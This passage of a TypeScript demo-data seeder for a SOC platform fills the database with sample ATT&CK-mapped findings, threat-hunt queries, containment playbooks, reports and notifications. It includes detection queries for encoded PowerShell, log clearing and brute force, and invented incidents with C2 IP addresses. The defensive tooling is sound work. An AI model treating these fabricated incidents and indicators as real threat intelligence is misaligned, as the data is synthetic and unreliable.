          sha256_hash: hash,
          collection_notes: 'Chain-of-custody preserved under offline SOC vault policy.',
          verification_status: e.status,
          verification_history:
            e.status === 'unverified'
              ? []
              : [
                  {
                    verified_at: minutesAgo(20),
                    verified_by: adminName,
                    computed_hash: e.status === 'mismatch' ? sha256('tampered-' + e.file) : hash,
                    expected_hash: hash,
                    status: e.status,
                    details: e.status === 'verified' ? 'SHA-256 digest matches original collection hash.' : 'Digest mismatch flagged during automated re-hash check.',
                  },
                ],
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  const findingSpecs = [
    { finding_id: 'FND-DEMO-001', inc: 'INC-2026-001', title: 'Confirmed Cobalt Strike Beacon Persistence', cat: 'command_and_control' as const, conf: 'confirmed' as const, ver: 'confirmed' as const, tid: 'T1071.001', tname: 'Web Protocols', tactic: 'Command and Control', evd: ['EVD-DEMO-001', 'EVD-DEMO-002'], alts: ['ALT-DEMO-1001'] },
    { finding_id: 'FND-DEMO-002', inc: 'INC-2026-001', title: 'Anti-Forensic Event Log Wiping Observed', cat: 'defense_evasion' as const, conf: 'confirmed' as const, ver: 'confirmed' as const, tid: 'T1070.001', tname: 'Clear Windows Event Logs', tactic: 'Defense Evasion', evd: ['EVD-DEMO-001'], alts: ['ALT-DEMO-1006'] },
    { finding_id: 'FND-DEMO-003', inc: 'INC-2026-002', title: 'Office Macro Spawned Encoded PowerShell', cat: 'execution' as const, conf: 'high' as const, ver: 'under_review' as const, tid: 'T1059.001', tname: 'PowerShell', tactic: 'Execution', evd: ['EVD-DEMO-003'], alts: ['ALT-DEMO-1004'] },
    { finding_id: 'FND-DEMO-004', inc: 'INC-2026-002', title: 'Credential Access Targeting LSASS Memory', cat: 'credential_access' as const, conf: 'high' as const, ver: 'confirmed' as const, tid: 'T1003.001', tname: 'LSASS Memory', tactic: 'Credential Access', evd: ['EVD-DEMO-004'], alts: ['ALT-DEMO-1002'] },
    { finding_id: 'FND-DEMO-005', inc: 'INC-2026-003', title: 'External Password Guessing Against AD Account', cat: 'credential_access' as const, conf: 'medium' as const, ver: 'draft' as const, tid: 'T1110', tname: 'Brute Force', tactic: 'Credential Access', evd: ['EVD-DEMO-005'], alts: ['ALT-DEMO-1003'] },
    { finding_id: 'FND-DEMO-006', inc: 'INC-2026-005', title: 'Suspicious Scheduled Task Root Cause Pending', cat: 'persistence' as const, conf: 'medium' as const, ver: 'under_review' as const, tid: 'T1053.005', tname: 'Scheduled Task', tactic: 'Persistence', evd: ['EVD-DEMO-006'], alts: ['ALT-DEMO-1011'] },
  ];
  for (const f of findingSpecs) {
    await InvestigationFinding.findOneAndUpdate(
      { finding_id: f.finding_id },
      {
        $set: {
          incident_id: incidentMap[f.inc]._id,
          title: f.title,
          description: `Forensic finding documented during ${f.inc} analysis linking ATT&CK ${f.tid} (${f.tname}).`,
          category: f.cat,
          confidence: f.conf,
          verification_status: f.ver,
          mitre_technique_id: f.tid,
          mitre_technique_name: f.tname,
          mitre_tactic: f.tactic,
          supporting_evidence_ids: f.evd,
          related_alert_ids: f.alts,
          related_event_ids: ['evt-demo-0001'],
          author: adminName,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  // ---------------------------------------------------------------------------
  // 12. THREAT HUNT QUERIES (6 saved hunts)
  // ---------------------------------------------------------------------------
  const huntSpecs = [
    { name: 'Encoded PowerShell Executions (24h)', description: 'Surface process creation events running hidden or base64-encoded PowerShell.', tags: ['execution', 'powershell', 'windows'], query: { group_operator: 'AND' as const, time_range: '24h', conditions: [{ field: 'process.name', operator: 'eq' as const, value: 'powershell.exe' }, { field: 'process.command_line', operator: 'contains' as const, value: '-Enc' }] } },
    { name: 'High-Volume Failed Logons (4625)', description: 'Identify potential brute-force or password spraying bursts across endpoints.', tags: ['auth', 'brute-force'], query: { group_operator: 'AND' as const, time_range: '24h', conditions: [{ field: 'event.code', operator: 'eq' as const, value: 4625 }] } },
    { name: 'Outbound Connections Matching Threat Intel', description: 'Find all network events with active IOC matches.', tags: ['c2', 'threat-intel', 'network'], query: { group_operator: 'AND' as const, time_range: '7d', conditions: [{ field: 'event.category', operator: 'eq' as const, value: 'network' }, { field: 'threat_intel_matches', operator: 'exists' as const, value: true }] } },
    { name: 'New Windows Services Installed (7045)', description: 'Hunt for persistence mechanisms registering services in non-standard paths.', tags: ['persistence', 'service'], query: { group_operator: 'AND' as const, time_range: '7d', conditions: [{ field: 'event.code', operator: 'eq' as const, value: 7045 }] } },
    { name: 'Audit Log Tampering Attempts (1102)', description: 'Locate any Windows Security log clearing events for immediate escalation.', tags: ['defense-evasion', 'critical'], query: { group_operator: 'AND' as const, time_range: '30d', conditions: [{ field: 'event.code', operator: 'eq' as const, value: 1102 }] } },
    { name: 'Linux SSH Root Brute Force', description: 'Filter failed SSH login attempts targeting root in DMZ Linux hosts.', tags: ['linux', 'ssh', 'dmz'], query: { group_operator: 'AND' as const, time_range: '24h', conditions: [{ field: 'event.action', operator: 'eq' as const, value: 'ssh_login_failed' }, { field: 'user.name', operator: 'eq' as const, value: 'root' }] } },
  ];
  for (const h of huntSpecs) {
    await ThreatHuntQuery.findOneAndUpdate(
      { name: h.name },
      { $set: { ...h, owner: adminName, is_shared: true } },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  // ---------------------------------------------------------------------------
  // 13. RESPONSE PLAYBOOKS (5) & EXECUTIONS (8)
  // ---------------------------------------------------------------------------
  const playbookSpecs = [
    {
      playbook_id: 'PB-DEMO-001',
      name: 'Isolate Compromised Endpoint',
      description: 'Marks endpoint under investigation, requests immediate telemetry snapshot, notifies SOC analysts, and isolates host from network pending approval.',
      category: 'CONTAINMENT' as const,
      severity: 'CRITICAL' as const,
      enabled: true,
      version: 2,
      trigger_type: 'ALERT_TRIGGERED' as const,
      is_sensitive: true,
      actions: [
        { action_id: 'act_1', order: 1, action_type: 'MARK_ENDPOINT_INVESTIGATING' as const, name: 'Flag Endpoint Investigating', requires_approval: false },
        { action_id: 'act_2', order: 2, action_type: 'REQUEST_ENDPOINT_TELEMETRY' as const, name: 'Collect Snapshot Telemetry', requires_approval: false },
        { action_id: 'act_3', order: 3, action_type: 'ISOLATE_ENDPOINT' as const, name: 'Network Isolate Host', requires_approval: true },
        { action_id: 'act_4', order: 4, action_type: 'NOTIFY_ANALYSTS' as const, name: 'Notify On-Call SOC Lead', requires_approval: false },
      ],
    },
    {
      playbook_id: 'PB-DEMO-002',
      name: 'Critical Alert to Incident Escalation',
      description: 'Automatically creates a P1/P2 incident case from confirmed critical alerts and alerts responders.',
      category: 'INCIDENT_TRIAGE' as const,
      severity: 'HIGH' as const,
      enabled: true,
      version: 1,
      trigger_type: 'ALERT_TRIGGERED' as const,
      is_sensitive: false,
      actions: [
        { action_id: 'act_1', order: 1, action_type: 'CREATE_INCIDENT_FROM_ALERT' as const, name: 'Create Incident Case', requires_approval: false },
        { action_id: 'act_2', order: 2, action_type: 'NOTIFY_ANALYSTS' as const, name: 'Broadcast Escalation Notice', requires_approval: false },
      ],
    },
    {
      playbook_id: 'PB-DEMO-003',
      name: 'Revoke Compromised Agent Credential',
      description: 'Revokes API credentials for an endpoint agent suspected of tampering or lateral compromise.',
      category: 'REMEDIATION' as const,
      severity: 'CRITICAL' as const,
      enabled: true,
      version: 1,
      trigger_type: 'MANUAL' as const,
      is_sensitive: true,
      actions: [
        { action_id: 'act_1', order: 1, action_type: 'REVOKE_AGENT_CREDENTIAL' as const, name: 'Revoke Agent API Key', requires_approval: true },
        { action_id: 'act_2', order: 2, action_type: 'NOTIFY_ANALYSTS' as const, name: 'Log Credential Revocation', requires_approval: false },
      ],
    },
    {
      playbook_id: 'PB-DEMO-004',
      name: 'Endpoint Telemetry Deep Dive',
      description: 'Requests live process, service, and network socket telemetry from an endpoint during active hunting.',
      category: 'INVESTIGATION' as const,
      severity: 'MEDIUM' as const,
      enabled: true,
      version: 1,
      trigger_type: 'MANUAL' as const,
      is_sensitive: false,
      actions: [
        { action_id: 'act_1', order: 1, action_type: 'MARK_ENDPOINT_INVESTIGATING' as const, name: 'Tag Host Active Hunt', requires_approval: false },
        { action_id: 'act_2', order: 2, action_type: 'REQUEST_ENDPOINT_TELEMETRY' as const, name: 'Pull Endpoint Telemetry', requires_approval: false },
      ],
    },
    {
      playbook_id: 'PB-DEMO-005',
      name: 'Executive Incident Briefing Notification',
      description: 'Sends formatted status notifications when a P1 incident is declared.',
      category: 'NOTIFICATION' as const,
      severity: 'LOW' as const,
      enabled: false,
      version: 1,
      trigger_type: 'INCIDENT_DECLARED' as const,
      is_sensitive: false,
      actions: [
        { action_id: 'act_1', order: 1, action_type: 'NOTIFY_ANALYSTS' as const, name: 'Dispatch Briefing Alert', requires_approval: false },
      ],
    },
  ];
  const playbookMap: Record<string, any> = {};
  for (const pb of playbookSpecs) {
    const doc = await ResponsePlaybook.findOneAndUpdate(
      { playbook_id: pb.playbook_id },
      {
        $set: {
          ...pb,
          trigger_conditions: { min_severity: pb.severity, rule_ids: [], match_all_endpoints: false },
          version_history: [],
          created_by: adminName,
          updated_by: adminName,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    playbookMap[pb.playbook_id] = doc;
  }

  const executionSpecs = [
    { id: 'EXE-DEMO-001', pb: 'PB-DEMO-001', status: 'COMPLETED' as const, approval: 'APPROVED' as const, ep: 'ep_demo_win_exec02', reason: 'Confirmed C2 beaconing to 185.220.101.42', minsAgo: 38 },
    { id: 'EXE-DEMO-002', pb: 'PB-DEMO-003', status: 'PENDING_APPROVAL' as const, approval: 'PENDING' as const, ep: 'ep_demo_win_exec02', reason: 'Post-isolation agent credential rotation request', minsAgo: 14 },
    { id: 'EXE-DEMO-003', pb: 'PB-DEMO-001', status: 'PENDING_APPROVAL' as const, approval: 'PENDING' as const, ep: 'ep_demo_win_fin04', reason: 'LSASS MiniDump attempt requires host isolation approval', minsAgo: 9 },
    { id: 'EXE-DEMO-004', pb: 'PB-DEMO-002', status: 'COMPLETED' as const, approval: 'NOT_REQUIRED' as const, ep: 'ep_demo_win_dc01', reason: 'Auto-escalation for critical brute-force burst', minsAgo: 28 },
    { id: 'EXE-DEMO-005', pb: 'PB-DEMO-004', status: 'RUNNING' as const, approval: 'NOT_REQUIRED' as const, ep: 'ep_demo_lnx_web01', reason: 'Pulling live SSH and Nginx telemetry during brute force', minsAgo: 4 },
    { id: 'EXE-DEMO-006', pb: 'PB-DEMO-004', status: 'COMPLETED' as const, approval: 'NOT_REQUIRED' as const, ep: 'ep_demo_win_hr09', reason: 'Inspecting scheduled task EdgeSyncHelper', minsAgo: 118 },
    { id: 'EXE-DEMO-007', pb: 'PB-DEMO-001', status: 'FAILED' as const, approval: 'APPROVED' as const, ep: 'ep_demo_lnx_dev01', reason: 'Test containment against offline build runner', minsAgo: 240 },
    { id: 'EXE-DEMO-008', pb: 'PB-DEMO-002', status: 'REJECTED' as const, approval: 'REJECTED' as const, ep: 'ep_demo_lnx_k8s03', reason: 'Confirmed planned maintenance activity', minsAgo: 310 },
  ];
  for (const ex of executionSpecs) {
    const pb = playbookMap[ex.pb];
    const epDoc = endpoints[ex.ep];
    const ts = minutesAgo(ex.minsAgo);
    await PlaybookExecution.findOneAndUpdate(
      { execution_id: ex.id },
      {
        $set: {
          playbook_id: pb.playbook_id,
          playbook_name: pb.name,
          playbook_version: pb.version,
          playbook_snapshot: { name: pb.name, category: pb.category, severity: pb.severity },
          trigger_source: pb.trigger_type === 'ALERT_TRIGGERED' ? 'ALERT' : 'MANUAL',
          status: ex.status,
          target: {
            type: 'ENDPOINT',
            id: epDoc.endpoint_id,
            endpoint_id: epDoc.endpoint_id,
            hostname: epDoc.hostname,
            ip: epDoc.network_interfaces[0]?.ipv4[0],
            title: pb.name,
          },
          execution_reason: ex.reason,
          requested_by: { user_id: adminId.toString(), username: adminName, role: 'ADMIN' },
          requested_at: ts,
          approval: {
            required: pb.is_sensitive,
            status: ex.approval,
            ...(ex.approval === 'APPROVED' || ex.approval === 'REJECTED'
              ? { approver: { user_id: adminId.toString(), username: adminName, role: 'ADMIN' }, decided_at: new Date(ts.getTime() + 2 * 60 * 1000) }
              : {}),
          },
          started_at: ex.status !== 'PENDING_APPROVAL' && ex.status !== 'REJECTED' ? new Date(ts.getTime() + 3 * 60 * 1000) : undefined,
          completed_at: ex.status === 'COMPLETED' || ex.status === 'FAILED' ? new Date(ts.getTime() + 4 * 60 * 1000) : undefined,
          actions_results: pb.actions.map((act: any) => ({
            action_id: act.action_id,
            order: act.order,
            action_type: act.action_type,
            name: act.name,
            duration_ms: ex.status === 'COMPLETED' ? 420 + act.order * 180 : undefined,
            status: ex.status === 'COMPLETED' ? 'COMPLETED' : ex.status === 'FAILED' && act.order === 2 ? 'FAILED' : ex.status === 'RUNNING' && act.order === 1 ? 'RUNNING' : 'PENDING',
            output: ex.status === 'COMPLETED' ? { result: 'ok', host: epDoc.hostname } : undefined,
            error: ex.status === 'FAILED' && act.order === 2 ? 'Endpoint agent offline — telemetry pull timed out' : undefined,
          })),
          error_summary: ex.status === 'FAILED' ? 'Endpoint agent offline — unreachable for remote command.' : undefined,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  // ---------------------------------------------------------------------------
  // 14. GENERATED REPORTS (6 reports with rich previews)
  // ---------------------------------------------------------------------------
  const reportSpecs = [
    { report_id: 'RPT-DEMO-001', type: 'SOC_OVERVIEW' as const, title: 'Weekly Executive SOC Posture Summary', window: '7d' as const, metrics: { total_events: 180, total_alerts: 18, open_incidents: 5, active_endpoints: 8, online_agents: 6, mttd_minutes: 4.2, mttr_minutes: 38.5 }, days: 0.2 },
    { report_id: 'RPT-DEMO-002', type: 'ALERT_SUMMARY' as const, title: '24-Hour Alert Severity & Triage Breakdown', window: '24h' as const, metrics: { critical: 4, high: 5, medium: 5, low: 2, informational: 2, resolution_rate_pct: 61.1 }, days: 0.5 },
    { report_id: 'RPT-DEMO-003', type: 'INCIDENT_REPORT' as const, title: 'Active P1/P2 Incident Investigation Dossier', window: '7d' as const, metrics: { total_incidents: 6, p1_count: 2, p2_count: 2, contained_count: 1, evidence_items: 6, findings_count: 6 }, days: 1 },
    { report_id: 'RPT-DEMO-004', type: 'ENDPOINT_HEALTH' as const, title: 'Fleet Endpoint & Agent Health Audit', window: '24h' as const, metrics: { total_endpoints: 8, online: 6, degraded: 1, offline: 1, isolated: 1, investigating: 3 }, days: 2 },
    { report_id: 'RPT-DEMO-005', type: 'THREAT_INTELLIGENCE' as const, title: 'IOC Enrichment & Feed Coverage Report', window: '30d' as const, metrics: { total_iocs: 18, active_iocs: 15, total_feeds: 4, active_feeds: 3, match_events: 20 }, days: 3 },
    { report_id: 'RPT-DEMO-006', type: 'DETECTION_COVERAGE' as const, title: 'MITRE ATT&CK Detection Rule Coverage', window: '30d' as const, metrics: { total_rules: 12, enabled_rules: 11, total_triggers: 211, tactics_covered: 9 }, days: 5 },
  ];
  for (const r of reportSpecs) {
    const endDate = daysAgo(r.days);
    const startDate = new Date(endDate.getTime() - (r.window === '24h' ? 1 : r.window === '7d' ? 7 : 30) * 24 * 60 * 60 * 1000);
    await GeneratedReport.findOneAndUpdate(
      { report_id: r.report_id },
      {
        $set: {
          report_type: r.type,
          title: r.title,
          description: `Generated SOC analytics snapshot covering the ${r.window} reporting window.`,
          parameters: { time_window: r.window, start_date: startDate, end_date: endDate, filters: {} },
          summary_metrics: r.metrics,
          data_preview: {
            highlights: Object.entries(r.metrics).map(([k, v]) => ({ metric: k.replace(/_/g, ' '), value: v })),
            generated_note: 'Demo dataset snapshot ready for live preview and export.',
          },
          generated_by: { user_id: adminId.toString(), username: adminName, role: 'ADMIN' },
          generated_at: endDate,
          status: 'COMPLETED',
          is_archived: false,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  // ---------------------------------------------------------------------------
  // 15. SECURITY NOTIFICATIONS (6 notifications for admin + primary user)
  // ---------------------------------------------------------------------------
  const notifSpecs = [
    { event_type: 'NEW_DEVICE_LOGIN' as const, severity: 'warning' as const, title: 'New Analyst Session Detected', description: 'Signed in from Windows Chrome workstation (127.0.0.1) with valid session token.', read: false },
    { event_type: 'REPEATED_FAILED_AUTH' as const, severity: 'high' as const, title: 'Repeated Failed Authentication Alert', description: 'Elevated failed login volume observed on WIN-DC-01 from 45.155.205.233.', read: false },
    { event_type: 'MFA_ENABLED' as const, severity: 'info' as const, title: 'Security Policy Baseline Active', description: 'Platform RBAC and audit trail verification checks completed cleanly.', read: true },
  ];
  for (const userDoc of analysts.slice(0, 2)) {
    const existingCount = await SecurityNotification.countDocuments({ user_id: userDoc._id });
    if (existingCount < 3) {
      await SecurityNotification.insertMany(
        notifSpecs.map((n, idx) => ({
          user_id: userDoc._id,
          ...n,
          ip_address: '127.0.0.1',
          device: 'Windows 11 Desktop',
          browser: 'Chrome 131',
          read_at: n.read ? minutesAgo(120) : null,
          created_at: minutesAgo(15 + idx * 45),
        }))
      );
    }
  }

  await recordAudit({
    actor: {
      username: 'DEMO_SEEDER',
      role: 'ADMIN',
      ip_address: '127.0.0.1',
      user_agent: 'SentinelX Demo Data Seeder',
    },
    action: 'SYSTEM_DEMO_DATA_SEEDED',
    target_resource: { collection_name: 'all_soc_collections', resource_id: 'DEMO' },
    status: 'SUCCESS',
    metadata: {
      endpoints: endpointSpecs.length,
      agents: agentSpecs.length,
      log_sources: logSourceSpecs.length,
      events: totalDemoEvents,
      alerts: alertSpecs.length,
      incidents: incidentSpecs.length,
      iocs: iocSpecs.length,
      feeds: feedSpecs.length,
      playbooks: playbookSpecs.length,
      executions: executionSpecs.length,
      reports: reportSpecs.length,
    },
  });

  const summary = {
    endpoints: await Endpoint.countDocuments(),
    agents: await Agent.countDocuments(),
    log_sources: await LogSource.countDocuments(),
    detection_rules: await DetectionRule.countDocuments(),
    security_events: await SecurityEvent.countDocuments(),
    alerts: await Alert.countDocuments(),
    incidents: await Incident.countDocuments(),
    threat_feeds: await ThreatFeed.countDocuments(),
    threat_indicators: await ThreatIndicator.countDocuments(),
    threat_intel_match_logs: await ThreatIntelMatchLog.countDocuments(),
    threat_hunt_queries: await ThreatHuntQuery.countDocuments(),
    investigation_evidence: await InvestigationEvidence.countDocuments(),
    investigation_findings: await InvestigationFinding.countDocuments(),
    response_playbooks: await ResponsePlaybook.countDocuments(),
    playbook_executions: await PlaybookExecution.countDocuments(),
    generated_reports: await GeneratedReport.countDocuments(),
    security_notifications: await SecurityNotification.countDocuments(),
  };

  console.log('[DemoSeed] Completed! Collection counts:', summary);
  return summary;
}

if (process.argv[1]?.endsWith('seedDemoData.ts') || process.argv[1]?.endsWith('seedDemoData.js')) {
  (async () => {
    try {
      if (process.env.NODE_ENV === 'production') {
        throw new Error('Demo data seeder cannot run in production mode');
      }
      await connectDatabase();
      await runDemoSeed();
      await disconnectDatabase();
      process.exit(0);
    } catch (err) {
      console.error('[DemoSeed] Fatal error:', err);
      await disconnectDatabase().catch(() => {});
      process.exit(1);
    }
  })();
}
